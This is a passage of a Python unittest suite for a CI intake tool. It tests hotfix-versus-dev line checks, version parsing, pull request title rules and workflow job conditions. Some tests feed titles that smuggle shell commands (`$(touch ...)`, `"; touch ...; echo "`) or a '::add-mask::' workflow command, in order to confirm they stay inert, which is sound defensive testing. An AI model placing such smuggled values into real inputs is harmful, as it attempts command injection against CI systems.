        git(self.fx.dir, 'update-ref', 'refs/remotes/origin/dev', self.fx.change({'go.sum': None}))
        git(self.fx.dir, 'checkout', '-q', 'head')
        self.assert_allowed(self.hotfix({'go.sum': None}))

    def test_a_go_mod_with_one_line_moved_to_devs_version_is_allowed(self):
        self.assert_allowed(self.hotfix({'go.mod': GO_MOD.replace('v1.4.0', 'v1.4.2')}))
        self.assert_refused(
            self.hotfix({'go.mod': GO_MOD.replace('v1.4.0', 'v1.4.1')}),
            "go.mod: line 6 '\\tgithub.com/acme/lib v1.4.1' is not a line of dev's copy",
        )

    def test_a_line_differing_only_in_its_final_newline_matches(self):
        self.assert_allowed(self.hotfix({'main.go': self.FIXED.removesuffix('\n')}))
        self.assert_refused(
            self.hotfix({'main.go': self.FIXED.replace('}\n', '}\r\n')}),
            "main.go: line 3 'func fixed() {}\\r'",
        )

    def test_a_binary_file_meets_the_same_rule(self):
        (self.fx.dir / 'logo.png').write_bytes(self.LOGO)
        self.assert_allowed(self.hotfix({}))
        (self.fx.dir / 'logo.png').write_bytes(self.LOGO[:-1] + b'\xfe')
        self.assert_refused(self.hotfix({}), 'logo.png: line 3 ')

    def test_a_file_turned_symlink_is_judged_by_its_target_alone(self):
        (self.fx.dir / 'main.go').unlink()
        (self.fx.dir / 'main.go').symlink_to('package main')
        self.assert_allowed(self.hotfix({}))

    def gitlink(self, sha: str) -> None:
        (self.fx.dir / 'vendor/lib').mkdir(parents=True, exist_ok=True)
        git(self.fx.dir, 'update-index', '--add', '--cacheinfo', f'160000,{sha},vendor/lib')

    def test_a_gitlink_is_judged_by_its_subproject_commit_line(self):
        on_dev, other = '1' * 40, '2' * 40
        git(self.fx.dir, 'config', 'diff.submodule', 'log')
        git(self.fx.dir, 'checkout', '-q', 'dev')
        self.gitlink(on_dev)
        git(self.fx.dir, 'update-ref', 'refs/remotes/origin/dev', self.fx.commit('chore: pin lib'))
        git(self.fx.dir, 'checkout', '-q', 'head')
        self.gitlink(on_dev)
        self.assert_allowed(self.hotfix({}))
        self.gitlink(other)
        head = self.fx.change({})
        refused = f"vendor/lib: line 1 'Subproject commit {other}' is not a line of dev's copy"
        self.assert_refused(self.fx.run('hotfix/login', head), refused)
        git(self.fx.dir, 'config', 'diff.ignoreSubmodules', 'all')
        self.assert_refused(self.fx.run('hotfix/login', head), refused)

    def test_a_gitlink_is_read_whatever_a_checked_out_gitmodules_ignores(self):
        on_dev, other = '1' * 40, '2' * 40
        modules = {
            '.gitmodules': '[submodule "lib"]\n\tpath = vendor/lib\n\turl = ./lib\n\tignore = all\n'
        }
        # The base and dev hold the submodule and its .gitmodules; the head moves only the gitlink.
        git(self.fx.dir, 'checkout', '-q', '-b', 'lib-base', self.fx.base)
        self.gitlink(on_dev)
        base = self.fx.change(modules)
        git(self.fx.dir, 'update-ref', 'refs/remotes/origin/dev', base)
        git(self.fx.dir, 'checkout', '-q', '-b', 'lib-head', base)
        self.gitlink(other)
        self.assert_refused(
            self.fx.run('hotfix/login', self.fx.change({}), base=base),
            f"vendor/lib: line 1 'Subproject commit {other}' is not a line of dev's copy",
        )

    def apart(self, *named: str, files: dict[str, str | None] | None = None) -> tuple[int, str]:
        """A hotfix written in lines dev lacks, whose message names `named`."""
        self.fx.write(files or {'main.go': 'package main\n\nfunc repaired() {}\n'})
        footers = '\n'.join(f'Fixed-On-Dev: {sha}' for sha in named)
        return self.fx.run('hotfix/login', self.fx.commit(f'fix: refuse it\n\n{footers}'))

    def test_a_repair_in_other_lines_is_allowed_when_it_names_devs_repair(self):
        dev = git(self.fx.dir, 'rev-parse', 'dev')
        self.assert_refused(self.apart(), "'func repaired() {}' is not a line of dev's copy")
        code, out = self.apart(dev, files={'main.go': 'package main\n\nfunc other() {}\n'})
        self.assertEqual(code, 0, out)
        self.assertEqual(
            out.splitlines(),
            [
                '- intake: main.go differs from dev, compare it with the named repair',
                f'- intake: the squash message has to keep Fixed-On-Dev: {dev}',
                'intake: allowed',
            ],
        )

    def test_a_repair_that_only_removes_a_line_is_reminded_of_its_footer_too(self):
        dev = git(self.fx.dir, 'rev-parse', 'dev')
        code, out = self.apart(dev, files={'go.sum': ''})
        self.assertEqual(code, 0, out)
        self.assertIn(f'the squash message has to keep Fixed-On-Dev: {dev}', out)

    def test_a_footer_does_not_excuse_a_dependency_a_promotion_would_refuse(self):
        dev = git(self.fx.dir, 'rev-parse', 'dev')
        newer = GO_MOD.replace('lib v1.4.0', 'lib v1.4.3')
        self.assert_refused(self.apart(dev, files={'go.mod': newer}), 'go.mod: ', 'v1.4.3')
        older = GO_MOD.replace('lib v1.4.0', 'lib v1.4.1')
        self.assertEqual(self.apart(dev, files={'go.mod': older})[0], 0)

    def test_a_footer_does_not_excuse_a_dockerfile_step_a_promotion_would_refuse(self):
        dev = git(self.fx.dir, 'rev-parse', 'dev')
        self.assert_refused(self.apart(dev, files={'Dockerfile': DOCKERFILE}), 'Dockerfile: added')

    def test_a_footer_reads_the_same_with_crlf_and_above_another_footer(self):
        dev = git(self.fx.dir, 'rev-parse', 'dev')
        self.fx.write({'main.go': 'package main\n\nfunc repaired() {}\n'})
        breaking = 'BREAKING CHANGE: list the names first,\nthen update'
        message = f'sec!: refuse it\n\nFixed-On-Dev: {dev}\r\n{breaking}'
        code, out = self.fx.run('hotfix/login', self.fx.commit(message))
        self.assertEqual(code, 0, out)

    def test_a_named_repair_dev_does_not_hold_is_refused(self):
        dev = git(self.fx.dir, 'rev-parse', 'dev')
        for sha, why in (
            (dev[:12], f"Fixed-On-Dev: '{dev[:12]}' is not a full commit SHA"),
            ('', "Fixed-On-Dev: '' is not a full commit SHA"),
            ('f' * 40, f'Fixed-On-Dev: {"f" * 40} is not a commit of this repository'),
            (self.fx.base, f'Fixed-On-Dev: {self.fx.base} is in main already'),
        ):
            with self.subTest(sha=sha):
                git(self.fx.dir, 'reset', '-q', '--hard', self.fx.base)
                self.assert_refused(self.apart(sha), why)
                git(self.fx.dir, 'reset', '-q', '--hard', self.fx.base)
                self.assert_refused(self.apart(dev, sha), why)

    def test_a_repair_main_took_after_the_hotfix_branched_is_refused(self):
        dev = git(self.fx.dir, 'rev-parse', 'dev')
        self.fx.write({'main.go': 'package main\n\nfunc repaired() {}\n'})
        head = self.fx.commit(f'fix: refuse it\n\nFixed-On-Dev: {dev}')
        self.assertEqual(self.fx.run('hotfix/login', head)[0], 0)
        self.assert_refused(
            self.fx.run('hotfix/login', head, base=dev), f'Fixed-On-Dev: {dev} is in main already'
        )

    def test_a_named_commit_only_the_hotfix_holds_is_refused(self):
        first = self.fx.change({'go.sum': 'y\n'})
        self.assert_refused(self.apart(first), f'Fixed-On-Dev: {first} is not in dev')

    def test_a_hotfix_head_from_a_fork_is_refused(self):
        self.assert_refused(
            self.hotfix({'main.go': self.FIXED}, head_repo='someone/demo'),
            "comes from 'someone/demo'",
        )

    def test_no_origin_dev_is_an_input_error(self):
        git(self.fx.dir, 'update-ref', '-d', 'refs/remotes/origin/dev')
        code, out = self.hotfix({'main.go': self.FIXED})
        self.assertEqual(code, 2, out)
        self.assertIn('refs/remotes/origin/dev: not a commit', out)


class ReleaseLines(unittest.TestCase):
    def test_lines_per_versioning(self):
        cases = [
            ('semver', '1.2.3', {1}),
            ('semver', '0.4.0', {0}),
            ('go-semver', 'v2.0.0+incompatible', {2}),
            ('go-semver', 'v0.0.0-20260101000000-abcdefabcdef', {0}),
            ('go-version', '1.27.2', {(1, 27)}),
            ('go-version', '1.27', {(1, 27)}),
            ('go-version', '1.28rc1', {(1, 28)}),
            ('pep440', '1!2.0', {(1, 2)}),
            ('pep440', '2.0.0.post1', {(0, 2)}),
            ('docker', '3.24.2-alpine', {(3, '-alpine')}),
            ('loose', 'v1.9.0', {('', 1)}),
            ('range', '^1.2.0 || ~2.1', {1, 2}),
            ('range', '>=1.2.3 <2.0.0', {1, 2}),
            ('range', '1.x', {1}),
        ]
        for versioning, value, lines in cases:
            with self.subTest(versioning=versioning, value=value):
                self.assertEqual(inventory.release_lines(versioning, value), frozenset(lines))

    def test_unordered_values_have_no_line(self):
        for versioning, value in (
            ('semver', '1.2'),
            ('docker', 'latest'),
            ('range', '*'),
            ('range', 'latest'),
            ('range', 'workspace:^1.0.0'),
            ('range', 'git+https://x/y.git#v1.2.3'),
            ('', 'abc'),
        ):
            with self.subTest(versioning=versioning, value=value):
                self.assertIsNone(inventory.release_lines(versioning, value))


class Title(unittest.TestCase):
    def test_accepted(self):
        for title in (
            'feat: subtitles in mov_text tracks decode again',
            'fix(deps): update module github.com/acme/lib to v1.5.2 (main)',
            'chore(devdeps): update vitest monorepo to v4.1.11',
            'refactor(web/ui)!: drop the legacy theme',
            'sec: refuse a path outside the root',
            'perf: cache the parsed manifest',
            'fix: a title with `$(touch /tmp/x)` and "quotes"; exit 0',
        ):
            with self.subTest(title=title):
                self.assertEqual(intake.check_title(title), [])

    def test_a_title_holding_a_line_break_is_one_shown_annotation(self):
        out = []
        with (
            unittest.mock.patch.dict(os.environ, {'PR_TITLE': 'a\\b\r\n::add-mask::x'}),
            unittest.mock.patch(
                'builtins.print', lambda *a, **_: out.append(' '.join(map(str, a)))
            ),
        ):
            code = intake.main(['title'])
        self.assertEqual((code, len(out)), (1, 1), out)
        self.assertTrue(
            out[0].startswith("::error::pull request title 'a\\\\b\\r\\n::add-mask::x' is not `"),
            out[0],
        )

    def test_refused(self):
        for title in (
            'Update the readme',
            'Feat: capitalised type',
            'feat:no space',
            'feat:  ',
            'feat(): empty scope',
            'feat(a b): spaced scope',
            'fet: a typo',
            'build: an unrouted type',
            'release: promote dev into main',
            'Revert "feat: x"',
            'Merge branch main',
            'feat: first line\nsecond line',
            '',
        ):
            with self.subTest(title=title):
                self.assertEqual(len(intake.check_title(title)), 1)

    def test_every_type_is_one_both_cliff_configs_route_by_name(self):
        for config in ('cliff-stable.toml', 'cliff-alpha.toml'):
            parsers = tomllib.loads((ROOT / 'configs' / config).read_text())['git'][
                'commit_parsers'
            ]
            named = {m[1] for p in parsers for m in re.finditer(r'\^\[?([a-z]+)', p['message'])}
            with self.subTest(config=config):
                self.assertEqual(set(intake.TITLE_TYPES), named - {'release', 'erge'})


def action_body() -> tuple[dict, str]:
    step = next(s for s in yaml.safe_load(ACTION.read_text())['runs']['steps'] if 'run' in s)
    return step['env'], step['run']


class Action(unittest.TestCase):
    def test_pull_request_values_reach_the_script_through_env_only(self):
        env, run = action_body()
        self.assertNotIn('${{', run)
        self.assertEqual(env['PR_TITLE'], '${{ inputs.title }}')
        self.assertEqual(env['HEAD_REF'], '${{ inputs.head-ref }}')
        self.assertEqual(env['SYNC_SOURCE'], '${{ inputs.sync-source }}')

    def test_a_title_with_shell_metacharacters_is_data(self):
        _, run = action_body()
        with tempfile.TemporaryDirectory() as tmp:
            canary = Path(tmp) / 'ran'
            failures = Path(tmp) / 'failures'
            run = run.replace('/tmp/_ci_failures', str(failures))
            for title, code in (
                (f'fix: $(touch {canary}) `touch {canary}`', 0),
                (f'"; touch {canary}; echo "', 1),
            ):
                env = {
                    **os.environ,
                    'GITHUB_ACTION_PATH': str(ACTION.parent),
                    'CHECK': 'title',
                    'PR_TITLE': title,
                }
                with self.subTest(title=title):
                    proc = subprocess.run(
                        ['bash', '-c', run], env=env, capture_output=True, text=True, check=False
                    )
                    self.assertEqual(proc.returncode, code, proc.stdout + proc.stderr)
                    self.assertFalse(canary.exists())
            self.assertEqual(failures.read_text(), 'Pull request title\n')

    def test_the_synced_check_reads_the_event_payload_and_marks_a_refusal(self):
        _, run = action_body()
        fx = Fixture(Synced.files)
        self.addCleanup(fx.close)
        head = fx.change({'renovate.json': '{}\n'})
        with tempfile.TemporaryDirectory() as tmp:
            event, failures = Path(tmp, 'event.json'), Path(tmp, 'failures')
            event.write_text(json.dumps({'repository': TWO_BRANCH_REPOSITORY}))
            env = {
                **os.environ,
                'GITHUB_ACTION_PATH': str(ACTION.parent),
                'GITHUB_EVENT_PATH': str(event),
                'GITHUB_REPOSITORY': REPO,
                'CHECK': 'synced',
                'HEAD_REF': 'feat/x',
                'HEAD_REPO': REPO,
                'BASE_SHA': fx.base,
                'HEAD_SHA': head,
                'SYNC_SOURCE': str(ROOT),
            }
            proc = subprocess.run(
                ['bash', '-c', run.replace('/tmp/_ci_failures', str(failures))],
                cwd=fx.dir,
                env=env,
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(proc.returncode, 1, proc.stdout + proc.stderr)
            self.assertIn('::error::renovate.json: synced from cplieger/ci', proc.stdout)
            self.assertEqual(failures.read_text(), 'Pull request synced\n')

    def test_the_script_and_its_imports_ship_beside_the_action(self):
        for name in (
            'intake.py',
            'inventory.py',
            'release_channels.py',
            'classify-repos.py',
            'fanout.py',
            'ghrest.py',
            'workflow_commands.py',
        ):
            self.assertTrue((ACTION.parent / '..' / '..' / 'scripts' / name).is_file(), name)


def context(
    event: str,
    default_branch: str,
    base_ref: str = '',
    *,
    private=False,
    fork=False,
    repository=REPO,
) -> dict:
    """The expression contexts of a run: GitHub's event payload carries
    `name`, `private` and `fork` on every repository object."""
    owner, name = repository.split('/')
    payload = {'name': name, 'default_branch': default_branch, 'private': private, 'fork': fork}
    return {
        'github': {
            'event_name': event,
            'event': {'repository': payload},
            'base_ref': base_ref,
            'repository': repository,
            'repository_owner': owner,
        }
    }


def evaluate(expression: str, ctx: dict) -> bool:
    return workflow_replay.Scope(ctx, {}, []).condition(expression)


SYNC_OWNERS = ('cplieger', 'escarcelle')
SOURCES = tuple(f'{owner}/{name}' for owner in SYNC_OWNERS for name in ('ci', '.github'))
OUTSIDE = ('someone/demo', 'cplieger-fan/demo', *SOURCES)


class Workflow(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.jobs = yaml.safe_load(CI_YAML.read_text())['jobs']
        cls.job = cls.jobs['pr-policy']

    def step(self, name: str) -> dict:
        return next(s for s in self.job['steps'] if s.get('name') == name)

    def runs(self, ctx: dict[str, str]) -> list[str]:
        if not evaluate(self.job['if'], ctx):
            return []
        return [
            s.get('name', 'checkout')
            for s in self.job['steps']
            if 'if' not in s or s['if'] == 'always()' or evaluate(s['if'], ctx)
        ]

    def test_main_default_repos_skip_the_job(self):
        for event, base in (('pull_request', 'main'), ('push', ''), ('workflow_dispatch', '')):
            with self.subTest(event=event):
                self.assertEqual(self.runs(context(event, 'main', base)), [])

    def test_a_private_or_forked_dev_default_repo_skips_the_job(self):
        for flags in ({'private': True}, {'fork': True}):
            for base in ('dev', 'main'):
                with self.subTest(base=base, **flags):
                    self.assertEqual(self.runs(context('pull_request', 'dev', base, **flags)), [])

    def test_two_branch_pull_requests_check_the_title_and_main_intake(self):
        self.assertEqual(
            self.runs(context('pull_request', 'dev', 'dev')),
            ['Check out the ci source', 'Pull request title', 'Check results'],
        )
        self.assertEqual(
            self.runs(context('pull_request', 'dev', 'main')),
            [
                'checkout',
                'Check out the ci source',
                'Pull request title',
                'Main intake',
                'Check results',
            ],
        )
        self.assertEqual(self.runs(context('push', 'dev')), [])

    def test_both_checks_run_the_workflows_own_action_with_pull_request_values(self):
        title, main = self.step('Pull request title'), self.step('Main intake')
        for s in (title, main):
            self.assertEqual(s['uses'], './.cplieger-ci/actions/intake')
            self.assertTrue(s['continue-on-error'])
        self.assertEqual(
            title['with'], {'check': 'title', 'title': '${{ github.event.pull_request.title }}'}
        )
        self.assertEqual(main['with']['head-ref'], '${{ github.head_ref }}')
        checkout = next(s for s in self.job['steps'] if 'actions/checkout@' in s.get('uses', ''))
        self.assertEqual(checkout['with']['ref'], '${{ github.event.pull_request.head.sha }}')
        self.assertEqual(checkout['with']['fetch-depth'], 0)
        source = self.step('Check out the ci source')
        self.assertEqual(source['with']['ref'], '${{ job.workflow_sha }}')
        self.assertEqual(source['with']['path'], '.cplieger-ci')

    def check_results(self, base_ref: str, marker: str = '', **outcomes: str):
        step = self.step('Check results')
        self.assertEqual(step['if'], 'always()')
        with tempfile.TemporaryDirectory() as tmp:
            failures = Path(tmp, 'failures')
            if marker:
                failures.write_text(marker + '\n')
            env = {**os.environ}
            for name, expr in step['env'].items():
                if expr == '${{ github.base_ref }}':
                    env[name] = base_ref
                    continue
                if name == 'CI_TOOLS':
                    self.assertEqual(expr, '${{ github.workspace }}/.cplieger-ci/scripts')
                    env[name] = str(HERE)
                    continue
                step_id = re.fullmatch(r'\$\{\{ steps\.(\w+)\.outcome \}\}', expr)[1]
                env[name] = outcomes[step_id]
            run = step['run'].replace('/tmp/_ci_failures', str(failures))
            return subprocess.run(
                ['bash', '-e', '-c', run], env=env, capture_output=True, text=True, check=False
            )

    def test_the_outcomes_read_are_the_two_action_steps(self):
        self.assertEqual(self.step('Pull request title')['id'], 'title')
        self.assertEqual(self.step('Main intake')['id'], 'intake')

    def test_check_results_passes_when_both_checks_passed_or_intake_was_not_due(self):
        for base, intake_outcome in (('main', 'success'), ('dev', 'skipped')):
            with self.subTest(base=base):
                proc = self.check_results(base, title='success', intake=intake_outcome)
                self.assertEqual(proc.returncode, 0, proc.stdout + proc.stderr)
                self.assertIn('All validation steps passed', proc.stdout)

    def test_an_action_that_failed_without_a_marker_fails_the_job(self):
        for base, title, intake_outcome, named in (
            ('dev', 'failure', 'skipped', 'Pull request title'),
            ('main', 'success', 'failure', 'Pull request intake'),
            ('main', 'success', 'skipped', 'Pull request intake'),
            ('dev', 'skipped', 'skipped', 'Pull request title'),
        ):
            with self.subTest(base=base, title=title, intake=intake_outcome):
                proc = self.check_results(base, title=title, intake=intake_outcome)
                self.assertEqual(proc.returncode, 1, proc.stdout)
                self.assertIn(named, proc.stderr)

    def test_a_recorded_failure_still_fails_the_job(self):
        proc = self.check_results(
            'main', marker='Pull request intake', title='success', intake='success'
        )
        self.assertEqual(proc.returncode, 1)
        self.assertEqual(proc.stderr, 'Pull request intake\n')

    def aggregate(
        self,
        default_branch: str = 'dev',
        *,
        private=False,
        fork=False,
        repository=REPO,
        **results: str,
    ):
        validate = self.jobs['validate']
        self.assertIn('pr-policy', validate['needs'])
        self.assertIn('synced-paths', validate['needs'])
        step = next(
            s for s in validate['steps'] if s.get('name') == 'Aggregate CI dispatch results'
        )
        env = {**os.environ}
        scope = workflow_replay.Scope(
            context(
                'pull_request', default_branch, private=private, fork=fork, repository=repository
            ),
            {},
            [],
        )
        for name, expr in step['env'].items():
            if 'needs.' not in expr:
                env[name] = scope.render(expr)
                continue
            job = re.fullmatch(r'\$\{\{ needs\.([\w-]+)\.result \}\}', expr)[1]
            ran = ('detect', 'repo', 'markdown', *(['self-tests'] if repository == 'cplieger/ci' else []))
            env[name] = results.get(job, 'success' if job in ran else 'skipped')
        env['CI_TOOLS'] = str(HERE)
        with tempfile.NamedTemporaryFile(mode='r') as summary:
            env['GITHUB_STEP_SUMMARY'] = summary.name
            proc = subprocess.run(
                ['bash', '-c', step['run']], env=env, capture_output=True, text=True, check=False
            )
            return proc, summary.read()

    def test_validate_accepts_a_skipped_pr_policy(self):
        proc, summary = self.aggregate()
        self.assertEqual(proc.returncode, 0, proc.stdout + proc.stderr)
        self.assertIn('pr-policy: skipped', proc.stdout)
        self.assertIn('of 20 dispatched jobs', summary)
        self.assertIn('| pr-policy | skipped |\n', summary)

    def test_validate_fails_on_a_failed_pr_policy(self):
        for result in ('failure', 'cancelled'):
            with self.subTest(result=result):
                proc, _ = self.aggregate(**{'pr-policy': result})
                self.assertEqual(proc.returncode, 1)
                self.assertIn(f'::error::pr-policy job: {result}', proc.stdout)

    def test_a_private_or_forked_dev_default_validate_does_not_list_pr_policy(self):
        for flags, jobs in (({'private': True}, 19), ({'fork': True}, 18)):
            with self.subTest(**flags):
                proc, summary = self.aggregate('dev', go='success', **flags)
                self.assertEqual(proc.returncode, 0, proc.stdout + proc.stderr)
                self.assertNotIn('pr-policy', proc.stdout + summary)
                self.assertIn(f'of {jobs} dispatched jobs', summary)

    def test_validate_fails_on_a_failed_synced_paths_whatever_the_branch_model(self):
        for owner in SYNC_OWNERS:
            for default_branch, private in (('dev', False), ('dev', True), ('main', False)):
                for result in ('failure', 'cancelled'):
                    with self.subTest(
                        owner, default=default_branch, private=private, result=result
                    ):
                        proc, _ = self.aggregate(
                            default_branch,
                            private=private,
                            repository=f'{owner}/demo',
                            **{'synced-paths': result},
                        )
                        self.assertEqual(proc.returncode, 1)
                        self.assertIn(f'::error::synced-paths job: {result}', proc.stdout)

    def test_validate_lists_no_synced_paths_where_the_sync_never_writes(self):
        cases = [{'repository': repository} for repository in OUTSIDE] + [{'fork': True}]
        for case in cases:
            for default_branch in ('dev', 'main'):
                with self.subTest(default=default_branch, **case):
                    proc, summary = self.aggregate(default_branch, **case)
                    self.assertEqual(proc.returncode, 0, proc.stdout + proc.stderr)
                    self.assertNotIn('synced-paths', proc.stdout + summary)

    def test_a_main_default_validate_lists_synced_paths_and_no_pr_policy(self):
        proc, summary = self.aggregate('main', go='success', **{'synced-paths': 'success'})
        self.assertEqual(proc.returncode, 0, proc.stdout + proc.stderr)
        self.assertNotIn('pr-policy', proc.stdout)
        rows = ''.join(
            f'| {job} | {result} |\n'
            for job, result in (
                ('repo', 'success'),
                ('go', 'success'),
                ('go-nested', 'skipped'),
                ('go-os', 'skipped'),
                ('ts', 'skipped'),
                ('web', 'skipped'),
                ('ts-nested', 'skipped'),
                ('shell', 'skipped'),
                ('deadset', 'skipped'),
                ('perf', 'skipped'),
                ('docker', 'skipped'),
                ('docker-arm64', 'skipped'),
                ('markdown', 'success'),
                ('python', 'skipped'),
                ('scripts', 'skipped'),
                ('alerts', 'skipped'),
                ('copy-of', 'skipped'),
                ('renovate', 'skipped'),
                ('synced-paths', 'success'),
            )
        )
        self.assertEqual(
            summary,
            '## CI validate\n\n'
            '**ran 4 / skipped 15** (of 19 dispatched jobs; detect: success)\n\n'
            '| Job | Result |\n|---|---|\n' + rows,
        )


SYNCED_STEPS = [
    'checkout',
    'Check out the ci source',
    'Check out the sync source',
    'Synced paths',
]


class SyncedPathsJob(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.job = yaml.safe_load(CI_YAML.read_text())['jobs']['synced-paths']

    def step(self, name: str) -> dict:
        return next(s for s in self.job['steps'] if s.get('name') == name)

    def runs(self, ctx: dict, stable: str = 'false') -> list[str]:
        ctx['needs'] = {'detect': {'outputs': {'stable': stable}}}
        if not evaluate(self.job['if'], ctx):
            return []
        self.assertFalse([s for s in self.job['steps'] if 'if' in s])
        return [s.get('name', 'checkout') for s in self.job['steps']]

    def test_pushes_and_forks_skip_the_job(self):
        for event in ('push', 'workflow_dispatch'):
            for branch in ('dev', 'main'):
                with self.subTest(event=event, branch=branch):
                    self.assertEqual(self.runs(context(event, branch)), [])
        for base in ('dev', 'main'):
            with self.subTest(base=base):
                self.assertEqual(self.runs(context('pull_request', 'dev', base, fork=True)), [])

    def test_a_repository_the_sync_never_writes_skips_the_job(self):
        for repository in OUTSIDE:
            for default_branch in ('dev', 'main'):
                with self.subTest(repository=repository, default=default_branch):
                    ctx = context('pull_request', default_branch, 'main', repository=repository)
                    self.assertEqual(self.runs(ctx), [])

    def test_every_pull_request_of_a_sync_owner_runs_the_job(self):
        for owner in SYNC_OWNERS:
            for default_branch in ('dev', 'main'):
                for private in (False, True):
                    for base in ('dev', 'main'):
                        with self.subTest(
                            owner, default=default_branch, private=private, base=base
                        ):
                            ctx = context(
                                'pull_request',
                                default_branch,
                                base,
                                private=private,
                                repository=f'{owner}/demo',
                            )
                            self.assertEqual(self.runs(ctx), SYNCED_STEPS)

    def test_a_stable_branch_skips_the_job(self):
        ctx = context('pull_request', 'dev', 'main', repository='cplieger/demo')
        self.assertEqual(self.runs(ctx, stable='true'), [])

    def test_the_check_judges_the_head_against_the_sync_source(self):
        head = self.job['steps'][0]
        self.assertEqual(
            head['with'],
            {
                'persist-credentials': False,
                'ref': '${{ github.event.pull_request.head.sha }}',
                'fetch-depth': 0,
            },
        )
        self.assertEqual(
            self.step('Check out the ci source')['with'],
            {
                'repository': '${{ job.workflow_repository }}',
                'ref': '${{ job.workflow_sha }}',
                'path': '.cplieger-ci',
                'persist-credentials': False,
            },
        )
        # No ref is the default branch, the tree the sync copies from.
        self.assertEqual(
            self.step('Check out the sync source')['with'],
            {
                'repository': '${{ job.workflow_repository }}',
                'path': '.cplieger-ci-sync',
                'persist-credentials': False,
            },
        )
        synced = self.step('Synced paths')
        self.assertEqual(synced['uses'], './.cplieger-ci/actions/intake')
        self.assertNotIn('continue-on-error', synced)
        self.assertEqual(
            synced['with'],
            {
                'check': 'synced',
                'head-ref': '${{ github.head_ref }}',
                'head-repo': '${{ github.event.pull_request.head.repo.full_name }}',
                'base-sha': '${{ needs.detect.outputs.pr_base }}',
                'head-sha': '${{ github.event.pull_request.head.sha }}',
                'sync-source': '.cplieger-ci-sync',
            },
        )


if __name__ == '__main__':
    unittest.main()
